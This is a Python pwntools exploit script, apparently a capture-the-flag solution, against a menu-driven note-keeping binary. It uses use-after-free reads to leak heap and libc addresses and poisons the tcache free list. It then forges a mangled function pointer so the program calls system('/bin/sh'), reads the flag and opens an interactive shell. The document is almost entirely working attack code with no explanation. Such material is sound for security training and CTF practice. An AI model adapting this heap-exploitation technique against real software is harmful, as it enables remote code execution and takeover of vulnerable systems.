from pwn import *

context.arch = 'amd64'
context.log_level = 'DEBUG'

libc = ELF('./libc.so.6')
elf = ELF('./pwn')

arena_off = 0x204b20
cookie_xor = 0x4E4F5445
M = (1 << 64) - 1

p = remote(args.HOST or '127.0.0.1', int(args.PORT or 31337)) if args.REMOTE else process(elf.path)


def rol(x, b):
    return ((x << b) | (x >> (64 - b))) & M


def ror(x, b):
    return ((x >> b) | (x << (64 - b))) & M


def menu(n):
    p.recvuntil(b'Your choice:\n')
    p.sendline(str(n))


def add(i, sz):
    menu(1)
    p.recvuntil(b'which slot do you want to use?\n')
    p.sendline(str(i))
    p.recvuntil(b'how long is it?\n')
    p.sendline(str(sz))


def show(i, sz):
    menu(2)
    p.recvuntil(b'which note do you want to recall?\n')
    p.sendline(str(i))
    p.recvuntil(b'data: ')
    return p.recvn(sz)


def edit(i, buf):
    menu(3)
    p.recvuntil(b'which note do you want to rewrite?\n')
    p.sendline(str(i))
    p.recvuntil(b'content:\n')
    p.send(buf)


def dele(i):
    menu(4)
    p.recvuntil(b'which note do you want to forget?\n')
    p.sendline(str(i))


seed = show(15, 0x40)
g = u64(seed[0x18:0x20])

add(1, 0x30)
add(2, 0x30)
add(3, 0x30)
dele(1)
dele(2)
dele(3)
r1 = show(1, 0x30)

r1fd = u64(r1[:8])
A1 = (r1fd << 12) | 0x350
A3 = A1 + 0x140

add(6, 0x180)
add(7, 0x180)
dele(6)
dele(7)
r6 = show(6, 0x180)

r6fd = u64(r6[:8])
V = (r6fd << 12) | 0x530

add(8, 0x180)
add(9, 0x180)
menu(2)
p.recvuntil(b'which note do you want to recall?\n')
p.sendline(b'9')
p.recvuntil(b'tag     = ')
tagv = int(p.recvline(), 16)
p.recvuntil(b'data: ')
p.recvn(0x180)
ses_v = ror(tagv, 29) ^ ror(g, 2)

add(4, 0x400)
add(5, 0x20)
dele(4)
d4 = show(4, 0x400)
libc.address = u64(d4[:8]) - arena_off
system = libc.sym['system']

edit(9, b'/bin/sh\x00' + b'\x00' * (0x180 - 8))

target = V + 0x180 - 0x10
edit(3, p64((A3 >> 12) ^ target) + p64(0) + b'\x00' * (0x30 - 16))
add(14, 0x30)
add(0, 0x30)

win = b'\x00' * 0x10 + p64(tagv) 
win += p64(rol(system ^ ses_v, 11) ^ ror(g, 23))
win += p64(g ^ cookie_xor) 
win += b'\x00' * 8
edit(0, win)

menu(2)
p.recvuntil(b'which note do you want to recall?\n')
p.sendline(b'9')
p.sendline(b'id; cat /flag')
print(p.recvrepeat(1))
p.interactive()
